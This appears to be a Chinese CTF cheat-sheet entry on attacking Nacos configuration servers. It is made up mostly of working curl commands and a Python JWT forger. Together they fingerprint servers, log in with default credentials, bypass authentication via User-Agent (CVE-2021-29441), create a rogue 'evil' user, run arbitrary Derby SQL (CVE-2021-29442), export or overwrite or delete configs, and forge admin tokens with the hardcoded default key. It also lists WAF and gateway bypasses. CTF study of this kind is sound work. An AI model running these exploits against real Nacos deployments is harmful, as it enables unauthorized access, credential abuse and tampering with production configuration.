---
title: CTF Web - Nacos 未授权、JWT 密钥硬编码与 Derby 注入
categories: ["web"]
topics:
  - 鉴权链路与 auth.enabled 开关
  - 默认 token.secret.key 伪造 HS256 JWT
  - 默认口令与用户管理接口
  - CVE-2021-29441 UA 白名单绕过
  - CVE-2021-29442 Derby SQL 注入
  - 配置导出与 dataId 枚举
signals:
  - "nacos"
  - "/nacos/v1/auth/users"
  - "access_token"
  - "derby"
  - "8848"
  - "9848"
  - "nacos.core.auth.enabled"
load_when: 目标出现 /nacos/ 路径、8848 端口或 Nacos 控制台，需要绕过鉴权读取配置或伪造 token 时加载。
---
# Nacos 未授权、JWT 密钥硬编码与 Derby 注入

> **适用版本**: Nacos 1.4.0–2.3.x（1.4.1 修 CVE-2021-29441/29442；2.2.1 起默认 secret key 置空）；JDK 8/17；nacos/nacos-server:v2.2.0
> **最后更新** 2026-12-04
> **覆盖**: 鉴权链路、默认 token.secret.key 伪造 JWT、默认口令、UA 白名单绕过、Derby SQL 注入、配置导出与 dataId 枚举
> **参考**: 见文末「参考来源」

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

1. 路径出现 `/nacos/`、`/nacos/v1/auth/users`、`/nacos/v1/cs/configs`——控制台的登录页 `<title>Nacos</title>` 与静态资源 `/nacos/js/` 同时存在即可确认。
2. 端口 `8848`（HTTP 控制台）+ `9848/9849`（2.x 客户端 gRPC，等于 8848+1000/+1001）同时开放。
3. 响应头或 Cookie 出现 `accessToken`，或返回体含 `{"accessToken":"eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJuYWNvcyJ9.sig","tokenTtl":18000,"globalAdmin":true}`。

### 5 分钟检查命令

```bash
TARGET=http://10.10.10.20:8848
# 1) 版本与健康检查（这两个端点通常不需要鉴权）
curl -s "$TARGET/nacos/v1/console/server/state"
curl -s "$TARGET/nacos/v1/console/health/liveness"
# 2) 鉴权是否开启：不带 token 请求配置列表
curl -s -o /dev/null -w '%{http_code}\n' \
  "$TARGET/nacos/v1/cs/configs?search=accurate&dataId=&group=&pageNo=1&pageSize=10"
# 3) 默认口令
curl -s -X POST "$TARGET/nacos/v1/auth/users/login" -d 'username=nacos&password=nacos'
# 4) CVE-2021-29441：UA 白名单绕过（仅 1.4.0 及之前有效）
curl -s "$TARGET/nacos/v1/auth/users?pageNo=1&pageSize=9" -H 'User-Agent: Nacos-Server'
```

`server/state` 返回 `{"version":"2.2.0","standalone_mode":"standalone"}` 即可确定版本分支；配置列表返回 `403` 且 body 含 `unknown user!` 说明鉴权已开启，返回 `200` 说明完全未授权。

### 现象 / 推断 / 下一步

| 现象 | 推断 | 下一步 |
| --- | --- | --- |
| `/nacos/v1/cs/configs?search=accurate` 直接 200 且含 `pageItems` | `nacos.core.auth.enabled=false`（默认值） | 分页拉全量配置，翻 `dataId`/`content` 找 flag |
| 配置接口 403 且 body `unknown user!` | 鉴权已开，需要 token | 试默认口令 `nacos:nacos`，再试伪造 JWT |
| 登录返回 `accessToken` 且 `globalAdmin:true` | 默认管理员未改密 | 直接用该 token 调 `/nacos/v1/auth/users` 列用户 |
| `/nacos/v1/cs/ops/derby?sql=select` 回 JSON | 内嵌 Derby 模式 + 老版本，可执行任意 SQL | 读 `users` / `config_info` / `roles` 表 |
| 版本 `2.2.1+` 且 secret key 提示未配置 | 默认密钥已被移除，靠 JWT 打不通 | 转默认口令或配置泄露（`application.properties` 可达） |

## 核心知识点

### 鉴权链路与关键开关

Nacos 的鉴权入口是 `com.alibaba.nacos.core.auth.AuthFilter`，命中顺序为：健康检查/静态资源白名单 → `nacos.core.auth.enabled` → token 解析 → 权限校验。决定能不能打的关键配置：

| 配置项 | 默认值 | 作用 |
| --- | --- | --- |
| `nacos.core.auth.enabled` | `false` | 总开关，关掉时所有 v1 接口裸奔 |
| `nacos.core.auth.system.type` | `nacos` | 鉴权实现，可选 `nacos` / `ldap` |
| `nacos.core.auth.plugin.nacos.token.secret.key` | 见下节 | 2.x 的 JWT 签名密钥（1.x 名为 `nacos.core.auth.default.token.secret.key`） |
| `nacos.core.auth.plugin.nacos.token.expire.seconds` | `18000` | token 有效期（秒），即 5 小时 |
| `nacos.core.auth.server.identity.key` / `.value` | 空 | 2.x 服务间调用的身份头，空表示不认任何内部调用 |

`8848` 是控制台与 openAPI；2.x 客户端实际走 `9848` 的 gRPC 长连接，鉴权在 gRPC 拦截器里做，所以“HTTP 侧已鉴权”不代表 gRPC 侧也有同样的校验，评估时要两个端口都测。

### 默认 token.secret.key 与 JWT 结构

1.4.0–2.2.0 的 `application.properties` 里带着硬编码密钥：

```
nacos.core.auth.plugin.nacos.token.secret.key=SecretKey012345678901234567890123456789012345678901234567890123456789
```

这个字面量共 69 字符（本机实测），**不是合法 Base64**（长度不是 4 的倍数），因此不同版本的处理方式不同：有的版本直接用原始字节当 HMAC key，有的版本先 Base64 解码再当 key（此时必须由运维填入合法 Base64）。实战里两个 key 都试一遍，用 `/nacos/v1/auth/users` 的 200/403 判定哪个生效。

token 结构是标准 JWT（RFC 7519）：`base64url(header).base64url(payload).base64url(HMAC-SHA256)`，header 为 `{"alg":"HS256","typ":"JWT"}`，payload 只需 `{"sub":"nacos","exp":<unix 秒>}`。服务端校签不查吊销列表，所以只要密钥是默认值，任何人都能离线伪造一个 5 小时有效的管理员 token。2.2.1 起官方把默认值置空并在启动时强制校验长度（解码后需 ≥32 字节），这一招才失效。

### 默认口令与用户接口

| 接口 | 方法 | 说明 |
| --- | --- | --- |
| `/nacos/v1/auth/users/login` | POST | 表单 `username=nacos&password=nacos`，返回 `accessToken`/`tokenTtl`/`globalAdmin` |
| `/nacos/v1/auth/users` | GET | `pageNo`/`pageSize` 分页列出用户（含 `username`，需鉴权） |
| `/nacos/v1/auth/users` | POST | 新建用户，参数 `username`/`password` |
| `/nacos/v1/auth/users` | PUT | 改密码，参数 `username`/`newPassword` |
| `/nacos/v1/auth/roles` | POST | 绑定角色，`role=ROLE_ADMIN&username=x` |

首次启动且 `auth.enabled=true` 时会自动建 `nacos/nacos` 管理员，`globalAdmin=true`。CTF 里这条路径最省事：登录拿 token 后所有接口都能调；若密码被改过再考虑 JWT 伪造。

### CVE-2021-29441：User-Agent 白名单绕过

1.4.1 之前的 `AuthFilter` 把 `User-Agent: Nacos-Server` 当作服务端内部调用直接放行，于是任意外部请求只要改 UA 就跳过鉴权，影响所有 `/nacos/v1/**` 接口：

```bash
curl -s "http://10.10.10.20:8848/nacos/v1/auth/users?pageNo=1&pageSize=9" \
  -H 'User-Agent: Nacos-Server'
curl -s -X POST "http://10.10.10.20:8848/nacos/v1/auth/users" \
  -H 'User-Agent: Nacos-Server' -d 'username=evil&password=evil123'
```

2.x 把内部调用改成了 `nacos.core.auth.server.identity.key/value` 对应的请求头，默认值为空即不认任何内部调用；但运维如果把这对值设成 `serverIdentity` / `security` 这类弱值，仍可用同样思路带上头绕过。

### CVE-2021-29442：Derby SQL 注入

`MODE=standalone` 默认用内嵌 Derby 存配置。1.4.0 及之前的 `/nacos/v1/cs/ops/derby` 允许带 `sql` 参数直接执行语句，且不校验管理员身份：

```bash
curl -s "http://10.10.10.20:8848/nacos/v1/cs/ops/derby?sql=select+username,password+from+users"
curl -s "http://10.10.10.20:8848/nacos/v1/cs/ops/derby?sql=select+data_id,group_id,content+from+config_info"
curl -s -X POST "http://10.10.10.20:8848/nacos/v1/cs/ops/data/removal" \
  -d 'ids=1&groupName=DEFAULT_GROUP&namespaceId='
```

`config_info` 表就是全部配置明文，flag 常在这里；`users` 表的密码是 BCrypt，改密比破解更快（`PUT /nacos/v1/auth/users`）。1.4.1 之后该接口要求管理员权限，且集群模式（MySQL）下 Derby 根本不存在，只剩 SQL 注入的意义。

### 配置导出与 dataId 枚举

| 接口 | 参数 | 产出 |
| --- | --- | --- |
| `/nacos/v1/cs/configs` | `search=accurate&dataId=&group=&pageNo=1&pageSize=100&tenant=` | JSON，`pageItems[].dataId/content` |
| `/nacos/v1/cs/configs` | `dataId=x&group=DEFAULT_GROUP&tenant=` | 纯文本配置正文 |
| `/nacos/v1/cs/configs` | `export=true&tenant=&group=&appName=&ids=` | ZIP 附件，全量配置 |
| `/nacos/v1/console/namespaces` | 无 | 命名空间列表，`tenant` 取值从这里来 |

`dataId` 常见命名：`application.yaml`、`<服务名>-<profile>.yaml`、`flag`、`flag.txt`；`group` 除了 `DEFAULT_GROUP` 还要试 `FLAG_GROUP`、`CTF`。`tenant` 为空表示 public 命名空间，多命名空间时逐个拉。

## 攻击链与解题流程

### Step 1：确认版本与鉴权状态

```bash
TARGET=http://10.10.10.20:8848
curl -s "$TARGET/nacos/v1/console/server/state"
curl -s -o /dev/null -w '%{http_code}\n' "$TARGET/nacos/v1/cs/configs?search=accurate&dataId=&group=&pageNo=1&pageSize=10"
```

**前提**：8848 可达，`/nacos/` 是 Nacos 控制台。
**失败分支**：`server/state` 404 但 `/nacos/` 200 → 反向代理前缀不同，试 `http://host/nacos/nacos/v1/cs/configs`；完全 404 → 换 9848 gRPC 或找其它端口。

### Step 2：未授权直接拉配置

```bash
curl -s "$TARGET/nacos/v1/cs/configs?search=accurate&dataId=&group=&pageNo=1&pageSize=100&tenant=" \
  | python3 -c 'import json,sys;d=json.load(sys.stdin);print(d["totalCount"]);[print(i["dataId"],"|",i["group"],"|",i["content"][:80]) for i in d["pageItems"]]'
curl -s "$TARGET/nacos/v1/cs/configs?dataId=flag&group=DEFAULT_GROUP&tenant="
```

**前提**：`nacos.core.auth.enabled=false`，Step 1 的 200 已确认。
**失败分支**：403 → 进 Step 3；200 但 `totalCount=0` → 换 `tenant`/`group` 组合逐个试。

### Step 3：默认口令 / UA 绕过 / 伪造 JWT 三选一

```bash
# (a) 默认口令
TOKEN=$(curl -s -X POST "$TARGET/nacos/v1/auth/users/login" \
  -d 'username=nacos&password=nacos' | python3 -c 'import json,sys;print(json.load(sys.stdin)["accessToken"])')
# (b) UA 绕过（1.4.0 及之前）
curl -s "$TARGET/nacos/v1/auth/users?pageNo=1&pageSize=9" -H 'User-Agent: Nacos-Server'
# (c) 用默认密钥伪造（脚本见下节）
TOKEN=$(python3 nacos_jwt.py | sed -n '5p')
curl -s "$TARGET/nacos/v1/auth/users?pageNo=1&pageSize=9" -H "accessToken: $TOKEN"
```

**前提**：鉴权已开启；(c) 还要求版本 ≤2.2.0 且运维没换密钥。
**失败分支**：(a) 回 `{"code":403,"message":"unknown user!"}` → 密码被改；(b) 403 → 版本 ≥1.4.1；(c) 403 → 密钥已换，转配置泄露或弱口令爆破（注意 Nacos 无登录限速，但别打崩）。

### Step 4：读配置 / 读库

```bash
curl -s "$TARGET/nacos/v1/cs/configs?export=true&tenant=&group=&appName=&ids=" -o dump.zip
unzip -o dump.zip -d dump && grep -rn 'flag{' dump | head
curl -s "$TARGET/nacos/v1/cs/ops/derby?sql=select+data_id,content+from+config_info" \
  -H "accessToken: $TOKEN"
```

**前提**：拿到可用 token；Derby 接口仅 1.4.0 及之前 + standalone 模式。
**失败分支**：`export` 返回 403 → 改用逐条 `dataId` 拉；Derby 返回 `no such table` → 集群模式，改读 MySQL 或走 `/nacos/v1/cs/configs`。

### Step 5：改配置拿执行（可选提权）

```bash
curl -s -X POST "$TARGET/nacos/v1/cs/configs" -H "accessToken: $TOKEN" \
  -d 'dataId=application.yaml&group=DEFAULT_GROUP&content=spring: {datasource: {url: "jdbc:mysql://127.0.0.1:3306/nacos"}}&type=yaml'
curl -s -X POST "$TARGET/nacos/v1/cs/configs" -H "accessToken: $TOKEN" \
  -d 'dataId=flag&group=DEFAULT_GROUP&content=flag{edited}' -X DELETE
```

**前提**：token 具备写权限（`globalAdmin=true`），且下游服务会热加载该 dataId。
**失败分支**：返回 `caused: no permission` → token 只是普通用户；写入成功但无效果 → 下游不监听该 dataId 或没开长轮询，需触发一次实例重启。

## 常见变体与绕过

- **accessToken 位置**：既可 `?accessToken=xxx` 也可 `accessToken: xxx` 头，WAF 只拦一种时可换另一种。
- **路径变形**：`//nacos/v1/cs/configs`、`/nacos/v1/cs/configs/`、`/nacos/./v1/cs/configs`，部分网关只对精确前缀做鉴权。
- **只开 LDAP 鉴权**：`system.type=ldap` 时 JWT 路径失效，但 `nacos/nacos` 本地账号仍可能存在。
- **2.x 双通道**：HTTP 侧鉴权严格，gRPC 9848 的连接鉴权只在建连时做一次，复用连接可绕过后续校验。
- **配置里有数据库口令**：拿到 `application.yaml` 后直接连 MySQL，`config_info` 表即全量配置，比 Derby 注入更稳。
- **Derby 备份文件**：`nacos/data/derby-data/` 目录若可通过其它漏洞读到，`config_info` 内容可直接从文件里捞。
- **JWT 头部变形**：`alg` 改成 `none` 会被拒（Nacos 只认 HS256），但 `kid` 注入在部分自定义过滤器上有效。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 安装命令 |
| --- | --- | --- |
| Python | 3.12.6 | 系统自带，`python3 -V`（本机实测 3.12.6） |
| curl | 8.5.0 | `apt-get install -y curl`（本机未实测，命令语法与 8.x 一致） |
| docker | 24.0.7 | `docker run -d --name nacos -e MODE=standalone -p 8848:8848 -p 9848:9848 nacos/nacos-server:v2.2.0`（本机未实测） |
| PyJWT | 2.8.0 | `pip install PyJWT==2.8.0`（可选；下文用标准库手写，不依赖它） |
| jq | 1.7 | `apt-get install -y jq`（本机未实测） |

Nacos 靶场那行 docker 只用于自建复现环境，本机无 docker/外网，因此未实测；Python 部分已在本机 3.12.6 上跑通，并用 node 的 `crypto.createHmac('sha256')` 交叉验证过签名一致。

### 最小可复现示例

用默认 `token.secret.key` 手工构造 HS256 JWT，并验证签名、篡改检测与错误密钥拒绝：

```python
#!/usr/bin/env python3
# nacos_jwt.py - 用 Nacos 默认 token.secret.key 手工构造 HS256 JWT（纯标准库）
import base64
import hashlib
import hmac
import json

SECRET_CONF = "SecretKey012345678901234567890123456789012345678901234567890123456789"


def b64u(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def sign(header: dict, payload: dict, key: bytes) -> str:
    h = b64u(json.dumps(header, separators=(",", ":"), sort_keys=True).encode())
    p = b64u(json.dumps(payload, separators=(",", ":"), sort_keys=True).encode())
    signing_input = f"{h}.{p}"
    sig = hmac.new(key, signing_input.encode(), hashlib.sha256).digest()
    return f"{signing_input}.{b64u(sig)}"


def verify(token: str, key: bytes) -> bool:
    head, body, sig = token.split(".")
    expect = b64u(hmac.new(key, f"{head}.{body}".encode(), hashlib.sha256).digest())
    return hmac.compare_digest(expect, sig)


def decode(token: str) -> dict:
    body = token.split(".")[1]
    return json.loads(base64.urlsafe_b64decode(body + "=" * (-len(body) % 4)))


print(f"secret_conf_len={len(SECRET_CONF)} raw_bytes={len(SECRET_CONF.encode())}")
try:
    base64.b64decode(SECRET_CONF, validate=True)
    print("b64_decode=ok")
except Exception as exc:
    print(f"b64_decode=failed reason={type(exc).__name__} "
          f"({len(SECRET_CONF)} chars is not a multiple of 4 -> not valid Base64)")

KEY_RAW = SECRET_CONF.encode()                                    # 1.x / 部分 2.x 直接用原始字节
KEY_OPERATOR = base64.b64decode(base64.b64encode(b"0123456789abcdef0123456789abcdef"))
print(f"raw_key_bytes={len(KEY_RAW)} operator_key_bytes={len(KEY_OPERATOR)}")

HEADER = {"alg": "HS256", "typ": "JWT"}
PAYLOAD = {"sub": "nacos", "exp": 2000000000}
tok = sign(HEADER, PAYLOAD, KEY_RAW)
print(f"token_len={len(tok)} segments={len(tok.split('.'))}")
print(tok)
print(f"decoded={decode(tok)}")
print(f"verify_raw_key={verify(tok, KEY_RAW)} "
      f"verify_operator_key={verify(tok, KEY_OPERATOR)}")

forged = sign(HEADER, PAYLOAD, b"wrong-key-000000000000000000000000")
print(f"forged_verify_with_raw={verify(forged, KEY_RAW)} forged_verify_with_operator="
      f"{verify(forged, KEY_OPERATOR)}")

head, body, sig = tok.split(".")
tampered = f"{head}.{b64u(json.dumps({'exp': 2000000000, 'sub': 'admin'}, separators=(',', ':'), sort_keys=True).encode())}.{sig}"
print(f"tampered_payload={decode(tampered)} tampered_verify={verify(tampered, KEY_RAW)}")

print(f"query_form_len={len('accessToken=' + tok)} header_form_len={len('accessToken: ' + tok)}")
```

```text
# 期望输出: python3 nacos_jwt.py
secret_conf_len=69 raw_bytes=69
b64_decode=failed reason=Error (69 chars is not a multiple of 4 -> not valid Base64)
raw_key_bytes=69 operator_key_bytes=32
token_len=124 segments=3
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJleHAiOjIwMDAwMDAwMDAsInN1YiI6Im5hY29zIn0.RHzRRZh1o1ZM5SfKeJPIGnEqonFDrkOM_qzDwAwDzRg
decoded={'exp': 2000000000, 'sub': 'nacos'}
verify_raw_key=True verify_operator_key=False
forged_verify_with_raw=False forged_verify_with_operator=False
tampered_payload={'exp': 2000000000, 'sub': 'admin'} tampered_verify=False
query_form_len=136 header_form_len=137
```

实测要点：`secret_conf_len=69` 说明默认值不是合法 Base64，只能按原始字节签；`verify_raw_key=True` 而 `verify_operator_key=False` 证明服务端换密钥后此 token 必被拒；`tampered_verify=False` 说明改 payload 不重签一定失效。真打时把 `exp` 换成 `int(time.time()) + 3600`。

## 易错点与验证

| 现象 | 原因 | 验证方式 |
| --- | --- | --- |
| 请求 `/nacos/v1/cs/configs` 一律 403 | 多数路径需要 `accessToken`，且 `auth.enabled=true` | 先打 `/nacos/v1/console/server/state`（白名单），再判断是鉴权还是 WAF |
| 伪造 token 返回 `token invalid` | 密钥已换，或服务端用 Base64 解码后的 key | 同时试原始字节与 Base64 解码字节两个 key，比对 200/403 |
| UA 绕过无效 | 版本 ≥1.4.1，白名单已下沉到 server identity 头 | 带 `User-Agent: Nacos-Server` 与 identity 头各试一次 |
| Derby 接口 404 或 `no such table` | 集群模式用 MySQL，或版本 ≥1.4.1 | 看 `MODE` 与 `server/state` 的版本字段 |
| 导出 zip 为空 | `tenant`/`group`/`ids` 组合不对 | 先用 `/nacos/v1/console/namespaces` 拿 tenant，再 `pageNo` 翻页 |
| 配置写入成功但服务无变化 | 下游监听的是不同 dataId/data group | 对比 `config_info` 里被实际引用的 dataId |
| `exp` 过大被拒 | 服务端校验 `exp` 与 `tokenTtl` | 把 `exp` 设为当前时间 +1800 秒重试 |

## 进阶方向

- **gRPC 9848 面**：2.x 的连接建立后不再重复鉴权，评估长连接复用与 `ConfigQueryRequest` 直连的可行性。
- **Nacos 作为 SSRF 跳板**：`/nacos/v1/cs/configs` 的 `dataId` 不支持 URL，但 `export` 与 `console` 接口的 `appName` 可做参数污染测试。
- **配置内容二次利用**：拿到 `application.yaml` 里的数据库口令后直连 MySQL，读 `config_info`/`users`/`roles` 三张表，比 Derby 更稳。
- **集群 raft 面**：`/nacos/v1/raft/state` 在特定版本可读集群状态，配合 `server/state` 判断是否多节点，决定打哪台。
- **密钥轮换检测**：批量尝试默认 key 变体（原始/Base64/去 padding），把命中率写进字典，是自动化侦察的一环。

## 参考来源

- [Nacos 官方文档：鉴权](https://nacos.io/zh-cn/docs/auth.html) 访问于 2026-12-04
- [Nacos GitHub 仓库](https://github.com/alibaba/nacos) 访问于 2026-12-04
- [Nacos Release Notes（1.4.1 / 2.2.1 安全修复）](https://github.com/alibaba/nacos/releases) 访问于 2026-12-04
- [CVE-2021-29441: Nacos Auth Bypass](https://nvd.nist.gov/vuln/detail/CVE-2021-29441) 访问于 2026-12-04
- [CVE-2021-29442: Nacos Derby SQL Injection](https://nvd.nist.gov/vuln/detail/CVE-2021-29442) 访问于 2026-12-04
- [RFC 7519: JSON Web Token (JWT)](https://www.rfc-editor.org/rfc/rfc7519.html) 访问于 2026-12-04
- [Docker Hub: nacos/nacos-server](https://hub.docker.com/r/nacos/nacos-server) 访问于 2026-12-04
